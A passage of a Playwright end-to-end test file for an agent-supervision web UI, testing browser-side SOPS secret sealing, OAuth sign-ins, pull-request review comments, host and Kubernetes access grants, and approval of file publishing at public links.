  const { join } = await import('node:path');
  const dir = mkdtempSync(join(tmpdir(), 'sealed-'));
  try {
    writeFileSync(join(dir, 'oauth.sops.yaml'), sealed);
    return execFileSync('sops', ['decrypt', 'oauth.sops.yaml'], {
      cwd: dir,
      env: { ...process.env, SOPS_AGE_KEY: SOPS_IDENTITY, SOPS_AGE_KEY_FILE: '' },
    }).toString();
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

test('a secret is sealed in the browser, and only the sealed file leaves it', async ({ page }) => {
  const secret = 'hunter2-only-the-secret-holds-this';
  const certificate = '-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgIU\n-----END CERTIFICATE-----';
  // Everything the page sends, by HTTP or on its sockets, and what it stores.
  const sent: string[] = [];
  page.on('request', (request) => sent.push(`${request.url()} ${request.postData() ?? ''}`));
  page.on('websocket', (socket) => socket.on('framesent', ({ payload }) => sent.push(String(payload))));
  await createSession(page, 'Ask for a secret for sloppod');

  const card = page.getByTestId('secret-card');
  await expect(card).toHaveAttribute('data-state', 'open');
  await expect(card).toContainText('clusters/main/oauth.sops.yaml');
  // The tool call is the form, not another row beside it.
  await expect(page.getByTestId('tool-call').filter({ hasText: 'request_secret' })).toHaveCount(0);
  // The keys it seals to, folded, and where they came from: never the session's checkout.
  await expect(card.getByTestId('secret-key')).toHaveText('age1pq1e4vt5dkmgw2dx…37ndwyzmk8gy');
  await expect(card.getByRole('link', { name: '.sops.yaml on main, creation rule 1 (path_regex ^clusters/)' })).toHaveAttribute('href', /blob\/0123456789abcdef/);
  await expect(phase(page)).toHaveAttribute('title', /1 secret request/);

  // The inputs don't echo what's typed.
  const field = card.getByTestId('secret-field-CLIENT_SECRET');
  await expect(field).toHaveAttribute('type', 'password');
  await expect(card.getByTestId('secret-seal')).toBeDisabled();
  await field.fill(secret);
  await card.getByTestId('secret-field-CA').fill(certificate);

  const sealing = page.waitForRequest((request) => request.url().endsWith('/seal') && request.method() === 'POST');
  await card.getByTestId('secret-seal').click();
  const sealed = (JSON.parse((await sealing).postData()!) as { sealed: string }).sealed;
  await expect(card).toHaveAttribute('data-state', 'sealed');
  await expect(card.getByTestId('secret-status')).toHaveText('Sealed and written');
  await expect(card.getByTestId('secret-field-CLIENT_SECRET')).toHaveCount(0);

  // The sealed file keeps the public parts as written, holds the values encrypted, and opens to them with the key.
  expect(sealed).toContain('namespace: auth');
  expect(sealed).toMatch(/CLIENT_SECRET: ENC\[AES256_GCM,/);
  expect(sealed).toMatch(/CLIENT_ID: ENC\[AES256_GCM,/);
  expect(sealed).toContain('encrypted_regex: ^(data|stringData)$');
  const opened = await sopsDecrypt(sealed);
  expect(opened).toContain(secret);
  expect(opened).toContain('MIIBszCCAVmgAwIBAgIU');
  expect(opened).toContain('CLIENT_ID: dex');

  // Nothing the page sent or kept holds the values in plaintext.
  for (const value of [secret, 'MIIBszCCAVmgAwIBAgIU']) {
    expect(sent.filter((text) => text.includes(value))).toEqual([]);
    expect(sealed).not.toContain(value);
  }
  const stored = await page.evaluate(() => JSON.stringify({ ...localStorage }) + JSON.stringify({ ...sessionStorage }));
  expect(stored).not.toContain(secret);
});

test('a secret request declined tells the agent why, and keeps nothing typed', async ({ page }) => {
  await createSession(page, 'Ask for a secret for sloppod');
  const card = page.getByTestId('secret-card');
  await card.getByTestId('secret-field-CLIENT_SECRET').fill('typed and then thought better of');
  await card.getByTestId('secret-decline').click();
  await card.getByTestId('secret-decline-reason').fill('Use the staging credentials instead');
  await card.getByTestId('secret-decline-confirm').click();
  await expect(card).toHaveAttribute('data-state', 'declined');
  await expect(card.getByTestId('secret-reason')).toHaveText('Declined: Use the staging credentials instead');
  await expect(card.locator('input[type="password"]')).toHaveCount(0);
  await page.reload();
  await expect(page.getByTestId('secret-card')).toHaveAttribute('data-state', 'declined');
});

test('a secret field the user leaves empty on purpose is sealed empty', async ({ page }) => {
  await createSession(page, 'Ask for a secret for sloppod');
  const card = page.getByTestId('secret-card');
  await card.getByTestId('secret-field-CLIENT_SECRET').fill('s3cret-value');
  // A blank input alone isn't an answer.
  await expect(card.getByTestId('secret-seal')).toBeDisabled();
  await card.getByTestId('secret-empty-CA').check();
  await expect(card.getByTestId('secret-field-CA')).toBeDisabled();
  const sealing = page.waitForRequest((request) => request.url().endsWith('/seal') && request.method() === 'POST');
  await card.getByTestId('secret-seal').click();
  const sealed = (JSON.parse((await sealing).postData()!) as { sealed: string }).sealed;
  await expect(card).toHaveAttribute('data-state', 'sealed');
  const opened = await sopsDecrypt(sealed);
  expect(opened).toMatch(/CA: ["']{2}/);
  expect(opened).toContain('s3cret-value');
});

test('the owner signs in to an OAuth-only server from Settings, and a lapsed sign-in needs them on the dashboard', async ({ page }) => {
  const made: { id: string } = await (
    await page.request.post('/api/v1/capabilities', {
      data: { name: 'files', description: 'Shared files', mcp_url: 'https://files.example.com/oauth/mcp' },
    })
  ).json();
  try {
    await page.goto('/settings');
    const capability = page.getByTestId('capability').filter({ hasText: 'Shared files' });
    await capability.getByRole('button', { name: 'Sign in to files' }).click();
    const form = page.getByTestId('sign-in-form');
    await expect(form.getByTestId('sign-in-issuer')).toContainText('At https://auth.example.com');
    await expect(form.getByRole('textbox', { name: 'Scopes' })).toHaveValue('files:read offline_access');
    await form.getByRole('textbox', { name: 'Scopes' }).fill('files:read');
    await form.getByRole('button', { name: 'Sign in' }).click();
    // Through the authorization server and back to Settings, signed in.
    await expect(page).toHaveURL(/\/settings$/);
    await expect(capability.getByTestId('capability-signed-in')).toHaveText('Signed in at https://auth.example.com');
    const signIn = (await (await page.request.get('/api/v1/credentials')).json()).find(
      (c: { kind: string; config: { definition?: string } }) => c.kind === 'oauth' && c.config.definition === made.id,
    );
    expect(signIn.config.scopes).toEqual(['files:read']);

    await page.request.post('/_mock/sign-out', { data: { definition: made.id } });
    await page.goto('/');
    const lapsed = page.getByTestId('dashboard-sign-ins').getByTestId('dashboard-sign-in');
    await expect(lapsed).toContainText("server's sign-in has lapsed");
    await expect(lapsed).toContainText('invalid_grant');
    await page.goto('/settings');
    await expect(capability.getByTestId('capability-signed-out')).toContainText('Signed out');
  } finally {
    await page.request.delete(`/api/v1/capabilities/${made.id}`);
  }
});

test('a server whose authorization server takes no client sloppod can make asks for one registered by hand', async ({ page }) => {
  const made: { id: string } = await (
    await page.request.post('/api/v1/capabilities', {
      data: { name: 'wiki', description: 'The wiki', mcp_url: 'https://wiki.example.com/oauth/manual/mcp' },
    })
  ).json();
  try {
    await page.goto('/settings');
    const capability = page.getByTestId('capability').filter({ hasText: 'The wiki' });
    await capability.getByRole('button', { name: 'Sign in to wiki' }).click();
    const form = page.getByTestId('sign-in-form');
    await expect(form.getByTestId('sign-in-why')).toContainText('/oauth/callback');
    await expect(form.getByRole('button', { name: 'Sign in' })).toBeDisabled();
    await form.getByRole('textbox', { name: 'Client ID' }).fill('by-hand');
    await form.getByRole('button', { name: 'Sign in' }).click();
    await expect(capability.getByTestId('capability-signed-in')).toBeVisible();
  } finally {
    await page.request.delete(`/api/v1/capabilities/${made.id}`);
  }
});

test('comments on lines of a pull request go to its agent with the rejection (#52)', async ({ page }) => {
  const id = await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  const card = page.getByTestId('proposal-card');
  const detail = page.getByTestId('proposal-detail');
  await card.getByRole('button', { name: 'Review' }).click();
  const code = detail.getByTestId('diff').filter({ hasText: 'ui/src/lib/acp/connection.ts' });
  const composer = detail.getByTestId('comment-composer');
  await expect(page.getByTestId('proposal-approve')).toHaveClass(/(^|\s)bg-success(\s|$)/);
  await expect(page.getByTestId('proposal-reject')).toHaveClass(/border-danger/);

  // One line, from the button beside it.
  await code.getByRole('button', { name: 'Comment on line 1', exact: true }).click();
  await expect(composer).toContainText('Line 1');
  await expect(composer.getByRole('textbox', { name: 'Comment' })).toBeFocused();
  await composer.getByRole('textbox', { name: 'Comment' }).fill('Say what the unit is');
  await composer.getByRole('button', { name: 'Add comment' }).click();
  await expect(composer).toBeHidden();
  await expect(code.getByTestId('line-comment')).toHaveCount(1);
  await expect(code.getByTestId('line-comment')).toContainText('Say what the unit is');

  // A range by shift-click, with a suggestion that starts from its lines.
  await code.getByRole('button', { name: 'Comment on line 4', exact: true }).click();
  await code.getByRole('button', { name: 'Comment on line 5', exact: true }).click({ modifiers: ['Shift'] });
  await expect(composer).toContainText('Lines 4–5');
  await composer.getByRole('textbox', { name: 'Comment' }).fill('One field is enough');
  await composer.getByRole('button', { name: 'Suggest a change' }).click();
  const suggestion = composer.getByRole('textbox', { name: 'Suggested change' });
  await expect(suggestion).toHaveValue('  #timer: ReturnType<typeof setTimeout> | undefined;\n  #attempt = 0;');
  await suggestion.fill('  #attempt = 0;');
  await composer.getByRole('button', { name: 'Add comment' }).click();

  // A range by dragging across the gutter, in another file; Esc drops a comment being written, not the modal.
  const test_ = detail.getByTestId('diff').filter({ hasText: 'ui/tests/reconnect.spec.ts' });
  await test_.getByRole('button', { name: 'Comment on line 1', exact: true }).hover();
  await page.mouse.down();
  await test_.getByTestId('diff-row').filter({ hasText: "test('reconnects" }).hover();
  await page.mouse.up();
  await expect(composer).toContainText('Lines 1–3');
  await page.keyboard.press('Escape');
  await expect(composer).toBeHidden();
  await expect(detail).toBeVisible();
  await test_.getByRole('button', { name: 'Comment on line 2', exact: true }).hover();
  await page.mouse.down();
  await test_.getByTestId('diff-row').filter({ hasText: "test('reconnects" }).hover();
  await page.mouse.up();
  await expect(composer).toContainText('Lines 2–3');
  await composer.getByRole('textbox', { name: 'Comment' }).fill('Test the cap too');
  await composer.getByRole('button', { name: 'Add comment' }).click();

  // Drafts can be edited and deleted, and stay when the modal closes.
  await code.getByTestId('line-comment').first().getByRole('button', { name: 'Edit' }).click();
  await composer.getByRole('textbox', { name: 'Comment' }).fill('Say the unit in the name');
  await composer.getByRole('button', { name: 'Save comment' }).click();
  await expect(code.getByTestId('line-comment').first()).toContainText('Say the unit in the name');
  await page.keyboard.press('Escape');
  await expect(detail).toBeHidden();
  await card.getByRole('button', { name: 'Review' }).click();
  await expect(detail.getByTestId('line-comment')).toHaveCount(3);
  await test_.getByTestId('line-comment').getByRole('button', { name: 'Delete' }).click();
  await expect(detail.getByTestId('line-comment')).toHaveCount(2);

  // While there are comments, Reject is the prominent button; approving, which drops them, recedes but still works.
  const approve = page.getByTestId('proposal-approve');
  await expect(approve).toBeEnabled();
  await expect(approve).toHaveClass(/border-success/);
  await expect(page.getByTestId('proposal-reject')).toHaveClass(/(^|\s)bg-danger(\s|$)/);

  // Reject carries the comments with its reason.
  await page.getByRole('button', { name: 'Reject (2)…' }).click();
  const reason = page.getByRole('textbox', { name: 'Reason (optional)' });
  await expect(reason).toBeFocused();
  await expect(page.getByTestId('reject-comments-count')).toHaveText('2 comments on lines go with it.');
  await reason.fill('Tidy it before it goes out.');
  await page.getByRole('button', { name: 'Reject', exact: true }).click();
  await expect(detail).toBeHidden();

  const [proposal] = (await (await page.request.get(`/api/v1/proposals?session=${id}`)).json()) as Proposal[];
  expect(proposal.status).toBe('rejected');
  expect(proposal.reason).toBe('Tidy it before it goes out.');
  // The comments are kept with it, to read however the notice fares.
  const [kept] = await (await page.request.get(`/api/v1/proposals/${proposal.id}/change-requests`)).json();
  expect(kept.note).toBe('Tidy it before it goes out.');
  expect(kept.comments.map((c: { id: string }) => c.id)).toEqual(['c1', 'c2']);
  const notice = page.getByTestId('system-notice').filter({ hasText: 'Your proposal was rejected: Tidy it before it goes out.' });
  await expect(notice).toBeVisible();
  await expect(notice).toContainText('[c1] ui/src/lib/acp/connection.ts:1: Say the unit in the name');
  await expect(notice).toContainText('[c2] ui/src/lib/acp/connection.ts:4-5: One field is enough');
  await expect(agentMessages(page).filter({ hasText: "Understood, I'll leave that be." })).toBeVisible();
});

test('a request for changes from before Reject carried comments still shows, with its replies (#52)', async ({ page }) => {
  const id = await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  const [proposal] = (await (await page.request.get(`/api/v1/proposals?session=${id}`)).json()) as Proposal[];
  const seeded = await page.request.post('/_mock/change-request', {
    data: {
      proposal: proposal.id,
      note: 'Tidy it',
      comments: [{ id: 'c1', path: 'ui/src/lib/acp/connection.ts', side: 'new', line: 4, end_line: 5, body: 'One field is enough' }],
      replies: 'c1: dropped #timer',
    },
  });
  expect(seeded.status()).toBe(200);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  const asked = page.getByTestId('proposal-detail').getByTestId('change-requests');
  await expect(asked).toContainText('Changes you asked for (1)');
  await asked.getByText('Changes you asked for').click();
  await expect(asked.getByTestId('change-request-replies')).toHaveText('c1: dropped #timer');
  await expect(asked).toContainText('ui/src/lib/acp/connection.ts:4–5');
});

test("a stack's line comments name their layer, and removed lines are on the old side (#52)", async ({ page }) => {
  const id = await createSession(page, 'Propose a stack for sloppod');
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  const layer = detail.getByTestId('stack-layer').first();
  await layer.getByText('Back off when reconnecting').click();
  await layer.getByRole('button', { name: 'Comment on removed line 1' }).click();
  const composer = detail.getByTestId('comment-composer');
  await expect(composer).toContainText('Line 1, removed');
  await composer.getByRole('textbox', { name: 'Comment' }).fill('Keep the old name as an alias');
  await composer.getByRole('button', { name: 'Add comment' }).click();
  const sent = page.waitForRequest((request) => request.method() === 'POST' && request.url().includes('/reject'));
  await page.getByRole('button', { name: 'Reject (1)…' }).click();
  await page.getByRole('button', { name: 'Reject', exact: true }).click();
  await expect(detail).toBeHidden();

  const [proposal] = (await (await page.request.get(`/api/v1/proposals?session=${id}`)).json()) as Proposal[];
  const branch = (proposal.payload as { pull_requests: { head: string }[] }).pull_requests[0].head;
  const request = await sent;
  expect(new URL(request.url()).searchParams.get('seen')).toBe(proposal.version ?? null);
  expect(request.postDataJSON()).toEqual({
    comments: [{ path: 'ui/src/lib/acp/connection.ts', side: 'old', line: 1, body: 'Keep the old name as an alias', head: branch }],
  });
  await expect(page.getByTestId('system-notice')).toContainText(`[c1] ui/src/lib/acp/connection.ts:1 (removed lines) on ${branch}: Keep the old name as an alias`);
});

test("a rejection being written of a change whose branch moves isn't sent on the new diff (#52)", async ({ page }) => {
  const id = await createSession(page, 'Propose a PR for sloppod');
  await finishTurn(page);
  const detail = page.getByTestId('proposal-detail');
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  const code = detail.getByTestId('diff').filter({ hasText: 'ui/src/lib/acp/connection.ts' });
  await code.getByRole('button', { name: 'Comment on line 1', exact: true }).click();
  const composer = detail.getByTestId('comment-composer');
  await composer.getByRole('textbox', { name: 'Comment' }).fill('Say what the unit is');
  await composer.getByRole('button', { name: 'Add comment' }).click();
  await page.getByRole('button', { name: 'Reject (1)…' }).click();
  await expect(page.getByTestId('reject-comments-count')).toHaveText('1 comment on lines goes with it.');

  const [proposal] = (await (await page.request.get(`/api/v1/proposals?session=${id}`)).json()) as Proposal[];
  expect((await page.request.post('/_mock/proposal-moved', { data: { proposal: proposal.id } })).status()).toBe(200);
  await expect(page.getByText('Its branch moved while you were rejecting it')).toBeVisible();
  await expect(page.getByRole('button', { name: 'Reject', exact: true })).toBeHidden();
  await expect(page.getByRole('button', { name: 'Reject…' })).toBeVisible();
  const [still] = (await (await page.request.get(`/api/v1/proposals?session=${id}`)).json()) as Proposal[];
  expect(still.status).toBe('pending');
});

test("the reviewer's findings on the version shown are at their lines in the diff (#52)", async ({ page }) => {
  const id = await quietSession(page, 'findings at their lines');
  const diff = 'diff --git a/src/lib.rs b/src/lib.rs\n--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -1,2 +1,3 @@\n fn a() {}\n+fn b() { a() }\n fn c() {}\n';
  const head = 'c'.repeat(40);
  await mockProposal(page, {
    session: id,
    kind: 'github.pr.create',
    status: 'pending',
    payload: { repo: 'bo0tzz/sloppod', base: 'main', head: 'sloppod/x', head_sha: head, title: 'Add b', body: '', draft: false },
    diff,
    review: {
      verdict: 'pass',
      head_sha: head,
      summary: 'Fine.',
      findings: [
        { id: '1.1', severity: 'p2', category: 'naming', title: 'b says nothing', explanation: 'Name it for what it does.', path: 'src/lib.rs', line: 2 },
        { id: '1.2', severity: 'p2', category: 'tests', title: 'No test', explanation: 'Nothing covers b.' },
      ],
    },
  });
  await page.goto(`/sessions/${id}`);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  const finding = page.getByTestId('diff').getByTestId('diff-finding');
  await expect(finding).toHaveCount(1);
  await expect(finding).toContainText('p2');
  await expect(finding).toContainText('b says nothing');
  // Under the line it's about.
  const rows = page.getByTestId('diff').locator('tr');
  const at = await rows.evaluateAll((all) => all.findIndex((row) => row.querySelector('[data-testid="diff-finding"]')));
  await expect(rows.nth(at - 1)).toContainText('fn b() { a() }');
});

test('approves a request for a host for all the user\'s sessions, which Settings then lists', async ({ page }) => {
  await createSession(page, 'Please ask for a host');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'sloppod.grant.request');
  await expect(card.getByTestId('proposal-card-title')).toHaveText('Grant host to reach git.example.com');
  await expect(card.getByTestId('proposal-reason')).toContainText("git.example.com fails: it doesn't resolve");
  await card.getByTestId('proposal-host-scope').getByRole('checkbox').check();
  await expect(card).toContainText('remove it under Hosts in Settings');
  const approving = page.waitForRequest((request) => request.url().endsWith('/approve'));
  await card.getByRole('button', { name: 'Allow host', exact: true }).click();
  expect((await approving).postDataJSON()).toMatchObject({ scope: 'owner' });
  await expect(card).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText('All your sessions now reach git.example.com directly');

  await page.goto('/settings');
  const hosts = page.getByTestId('hosts-section');
  const listed = hosts.getByTestId('owner-host').filter({ hasText: 'git.example.com' });
  await expect(listed).toHaveCount(1);
  await listed.getByRole('button', { name: 'Remove git.example.com' }).click();
  await expect(listed).toHaveCount(0);
});

test('adds and removes a host for all sessions in Settings', async ({ page }) => {
  await page.goto('/settings');
  const hosts = page.getByTestId('hosts-section');
  await hosts.getByRole('textbox', { name: 'Host' }).fill('charts.example.net');
  await hosts.getByRole('button', { name: 'Add host' }).click();
  const listed = hosts.getByTestId('owner-host').filter({ hasText: 'charts.example.net' });
  await expect(listed).toHaveCount(1);
  // The same host again is refused, and says why.
  await hosts.getByRole('textbox', { name: 'Host' }).fill('charts.example.net');
  await hosts.getByRole('button', { name: 'Add host' }).click();
  await expect(hosts).toContainText('reach charts.example.net already');
  await hosts.getByRole('button', { name: /Show the \d+ package hosts/ }).click();
  await expect(hosts.getByTestId('package-hosts')).toContainText('crates.io');
  await listed.getByRole('button', { name: 'Remove charts.example.net' }).click();
  await expect(listed).toHaveCount(0);
});

test('grants a running session one host, and revokes it', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  const grants = await openGrants(page);
  const add = grants.getByTestId('add-grant');
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'host', exact: true }).click();
  await expect(add.getByRole('button', { name: 'Grant' })).toBeDisabled();
  await add.getByRole('textbox', { name: 'Host' }).fill('forgejo.example.org');
  const granting = page.waitForRequest((request) => request.url().endsWith('/grants') && request.method() === 'POST');
  await add.getByRole('button', { name: 'Grant' }).click();
  expect((await granting).postDataJSON()).toMatchObject({ capability: 'host', params: { host: 'forgejo.example.org' } });
  const host = grants.getByTestId('grant-host');
  await expect(host).toContainText('forgejo.example.org');
  await host.getByRole('button', { name: 'Revoke' }).click();
  await expect(host).toHaveCount(0);
});

test('grants a running session a namespace of its own with a quota, and changes the quota in place', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  const grants = await openGrants(page);
  const add = grants.getByTestId('add-grant');
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'namespace', exact: true }).click();
  // The deployment's default quota, and the most it allows.
  await expect(add.getByRole('textbox', { name: 'Memory' })).toHaveValue('4Gi');
  await expect(add.getByTestId('namespace-quota')).toContainText('At most 8 CPU, 16Gi of memory');
  await add.getByRole('textbox', { name: 'Memory' }).fill('8Gi');
  let granting = page.waitForRequest((request) => request.url().endsWith('/grants') && request.method() === 'POST');
  await add.getByRole('button', { name: 'Grant' }).click();
  expect((await granting).postDataJSON()).toMatchObject({
    capability: 'namespace',
    params: { quota: { cpu: '2', memory: '8Gi', storage: '10Gi', pods: '10' } },
  });
  const held = grants.getByTestId('grant-namespace');
  await expect(held).toContainText(/sloppod-s-/);
  await expect(held).toContainText('8Gi of memory');

  // Granted again, it starts from the quota it has and changes it rather than adding another.
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'namespace', exact: true }).click();
  await expect(add.getByRole('textbox', { name: 'Memory' })).toHaveValue('8Gi');
  await expect(add.getByTestId('namespace-quota')).toContainText('changes its quota in place');
  await add.getByRole('textbox', { name: 'Pods' }).fill('3');
  granting = page.waitForRequest((request) => request.url().endsWith('/grants') && request.method() === 'POST');
  await add.getByRole('button', { name: 'Grant' }).click();
  await granting;
  await expect(held).toHaveCount(1);
  await expect(held).toContainText('and 3 pods');
});


test('grants a running session Kubernetes access, showing its warnings and bounding its expiry first', async ({ page }) => {
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  const grants = await openGrants(page);
  const add = grants.getByTestId('add-grant');
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'kube', exact: true }).click();
  await expect(add.getByRole('button', { name: 'Grant' })).toBeDisabled();
  // A level that can't be granted now isn't offered.
  await add.getByRole('combobox', { name: 'Level' }).click();
  await expect(page.getByRole('option', { name: 'admin' })).toHaveCount(0);
  await page.getByRole('option', { name: 'write' }).click();
  await expect(add.getByRole('button', { name: 'Grant' })).toBeDisabled();

  // Into sloppod's own namespace it warns before it's granted.
  const scope = add.getByTestId('kube-scope');
  await scope.getByRole('checkbox', { name: 'sloppod' }).click();
  const check = add.getByTestId('kube-check');
  await expect(check).toContainText("can read sloppod's database password");
  await expect(check).toContainText('runs out within 8 hours');
  await scope.getByRole('checkbox', { name: 'sloppod' }).click();
  await scope.getByRole('checkbox', { name: 'app' }).click();
  await expect(check).toContainText('write (sloppod-kube-write) in app');
  await expect(check).not.toContainText('Beware');

  // A grant that writes runs out within the deployment's longest, by default at it.
  await add.getByRole('combobox', { name: 'Runs out' }).click();
  await expect(page.getByRole('option', { name: 'Never' })).toHaveCount(0);
  await expect(page.getByRole('option', { name: 'In a day' })).toHaveCount(0);
  await page.getByRole('option', { name: 'In 8 hours' }).click();
  // Refused as changed since its check, it's checked again before it can be granted.
  let refused = false;
  await page.route('**/api/v1/sessions/*/grants', async (route) => {
    if (refused) return route.fallback();
    refused = true;
    await route.fulfill({
      status: 409,
      contentType: 'application/json',
      body: JSON.stringify({ error: { code: 'conflict', message: 'what this grant reaches changed since it was checked; check it again' } }),
    });
  });
  const rechecking = page.waitForRequest((request) => request.url().endsWith('/kube/check'));
  await add.getByRole('button', { name: 'Grant' }).click();
  await expect(grants.getByText('changed since it was checked')).toBeVisible();
  await rechecking;
  await expect(check).toContainText('in app');
  // The longest is left to the runtime, which bounds it by its own clock; what was checked goes with it.
  const granting = page.waitForRequest((request) => request.url().endsWith('/grants') && request.method() === 'POST');
  await add.getByRole('button', { name: 'Grant' }).click();
  const sent = (await granting).postDataJSON();
  expect(sent).toMatchObject({ capability: 'kube', params: { level: 'write', namespaces: ['app'] } });
  expect(sent.params.checked).toBeTruthy();
  expect(sent.expires_at).toBeUndefined();
  const kube = grants.getByTestId('grant-kube');
  await expect(kube).toContainText('app');
  await expect(kube).toContainText('Runs out');

  // Its menu extends it only within the longest, and never makes it standing.
  await kube.getByRole('button', { name: 'Change kube' }).click();
  await expect(page.getByRole('menuitem', { name: 'Runs out in 8 hours' })).toBeVisible();
  await expect(page.getByRole('menuitem', { name: 'Runs out in a day' })).toHaveCount(0);
  await expect(page.getByRole('menuitem', { name: 'Never runs out' })).toHaveCount(0);
  await page.keyboard.press('Escape');

  // Reading across the cluster needs no expiry.
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await page.getByRole('option', { name: 'kube', exact: true }).click();
  await add.getByRole('combobox', { name: 'Level' }).click();
  await page.getByRole('option', { name: 'read' }).click();
  await add.getByTestId('kube-scope').getByRole('checkbox', { name: 'The whole cluster' }).click();
  await expect(check).toContainText('across the cluster');
  await add.getByRole('combobox', { name: 'Runs out' }).click();
  await page.getByRole('option', { name: 'Never' }).click();
  await add.getByRole('button', { name: 'Grant' }).click();
  await expect(grants.getByTestId('grant-kube')).toHaveCount(2);
  await expect(grants.getByTestId('grant-kube').nth(1)).toContainText('the cluster');
});

test('says when what Kubernetes access is offered could not be read, and reads it again', async ({ page }) => {
  let failed = false;
  await page.route('**/api/v1/kube', async (route) => {
    if (failed) return route.fallback();
    failed = true;
    await route.fulfill({ status: 500, contentType: 'application/json', body: JSON.stringify({ error: { code: 'internal', message: 'an internal error' } }) });
  });
  await createSession(page, 'Fix the build in bo0tzz/sloppod');
  const grants = await openGrants(page);
  const add = grants.getByTestId('add-grant');
  await expect(add.getByTestId('kube-offer-error')).toContainText('an internal error');
  await add.getByTestId('kube-offer-error').getByRole('button', { name: 'Retry' }).click();
  await expect(add.getByTestId('kube-offer-error')).toHaveCount(0);
  await add.getByRole('combobox', { name: 'Grant' }).click();
  await expect(page.getByRole('option', { name: 'kube', exact: true })).toBeVisible();
});

/** Stands in for the clipboard: records what's written to `window.copied`, counts the writes started in `window.started`, and refuses while `window.refuseClipboard`. */
async function stubClipboard(page: Page, refuse = false) {
  await page.addInitScript((refuse) => {
    const w = window as unknown as { copied: string[]; started: number; refuseClipboard: boolean };
    w.copied = [];
    w.started = 0;
    w.refuseClipboard = refuse;
    const refused = () => new DOMException('Denied', 'NotAllowedError');
    const clipboard = {
      write: async (items: ClipboardItem[]) => {
        w.started += 1;
        if (w.refuseClipboard) throw refused();
        w.copied.push(await (await items[0].getType('text/plain')).text());
      },
      writeText: async (text: string) => {
        w.started += 1;
        if (w.refuseClipboard) throw refused();
        w.copied.push(text);
      },
    };
    Object.defineProperty(navigator, 'clipboard', { value: clipboard, configurable: true });
  }, refuse);
}
const copiedTexts = (page: Page) => page.evaluate(() => (window as unknown as { copied: string[] }).copied);
const startedWrites = (page: Page) => page.evaluate(() => (window as unknown as { started: number }).started);
/** Holds requests to `url` until the returned function is called. */
async function holdRequests(page: Page, url: string | RegExp) {
  let release: () => void = () => undefined;
  const gate = new Promise<void>((resolve) => (release = resolve));
  await page.route(url, async (route) => {
    await gate;
    await route.continue();
  });
  return release;
}
const PUBLIC_LINK = /^http:\/\/[^/]+\/public\/[0-9a-f]+\/notes\.txt$/;

test('the agent proposes publishing a file: the review shows the frozen snapshot, and approving gives a public link', async ({ page }) => {
  await stubClipboard(page);
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Publish: out/report.html');
  const card = page.getByTestId('proposal-card');
  await expect(card).toHaveAttribute('data-kind', 'sloppod.shown.publish');
  await expect(card.getByTestId('proposal-card-title')).toHaveText('Publish report.html at a public link');
  await card.getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  const snapshot = detail.getByTestId('proposal-publish-snapshot');
  await expect(snapshot).toHaveAttribute('src', /\/api\/v1\/publications\/snapshots\/[0-9a-f-]+$/);
  await expect(snapshot).toHaveAttribute('sandbox', '');
  // Framed with no scripts: the page's own never runs.
  const frame = page.frameLocator('[data-testid="proposal-publish-snapshot"]');
  await expect(frame.locator('#served')).toHaveText('report.html');
  await expect(frame.locator('#parent')).toHaveText('unknown');
  // Its `<script>` won't run at the link either, and the owner hears so before approving.
  await expect(detail.getByTestId('proposal-publish-scripts-off')).toContainText("which won't run at its public link");
  await expect(detail.getByTestId('proposal-publish-previous')).toHaveCount(0);
  await detail.getByTestId('proposal-publish-expiry').selectOption('7');
  const releaseApproval = await holdRequests(page, /\/proposals\/[^/]+\/approve$/);
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  // The write starts in the click, before the runtime has answered, let alone made the link.
  await expect.poll(() => startedWrites(page)).toBe(1);
  await expect(detail.getByTestId('proposal-publishing')).toBeVisible();
  releaseApproval();
  // It stays on what it published, whose link went to the clipboard with the click on Publish.
  await expect(detail.getByTestId('published-link-status')).toHaveText('Published: link copied to your clipboard');
  const link = await detail.getByTestId('published-link-url').textContent();
  expect(link).toMatch(/^http:\/\/[^/]+\/public\/[0-9a-f]+\/report\.html$/);
  expect(await copiedTexts(page)).toEqual([link]);
  await page.keyboard.press('Escape');
  await expect(detail).toBeHidden();
  await expect(page.getByTestId('system-notice')).toContainText('is published at a public link');

  const list: { shown_id: string; url: string; expires_at?: string }[] = await (await page.request.get('/api/v1/publications')).json();
  const shown: { id: string; publication?: { url: string } }[] = await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json();
  const published = list.find((p) => p.shown_id === shown[0].id);
  expect(published?.url).toMatch(/^\/public\/[0-9a-f]+\/report\.html$/);
  expect(published?.expires_at).toBeTruthy();

  // The card offers its link once its records are fetched again.
  await page.reload();
  const shownCard = page.getByTestId('shown-card');
  await expect(shownCard.getByTestId('shown-copy-link')).toBeVisible();
  await expect(shownCard.getByTestId('shown-publish')).toHaveText('Publish again');
});

test('approving a publish from the dashboard stays on it through a refresh that leaves it out, and copies its link', async ({ page }) => {
  await stubClipboard(page);
  await createSession(page, 'Publish: out/report.html');
  await expect(page.getByTestId('proposal-card')).toBeVisible();
  // The runtime's dashboard leaves out a proposal approved but not yet carried out; after approving, this one leaves it
  // out altogether, so only the modal's own asking brings its outcome.
  let approved = false;
  let refreshes = 0;
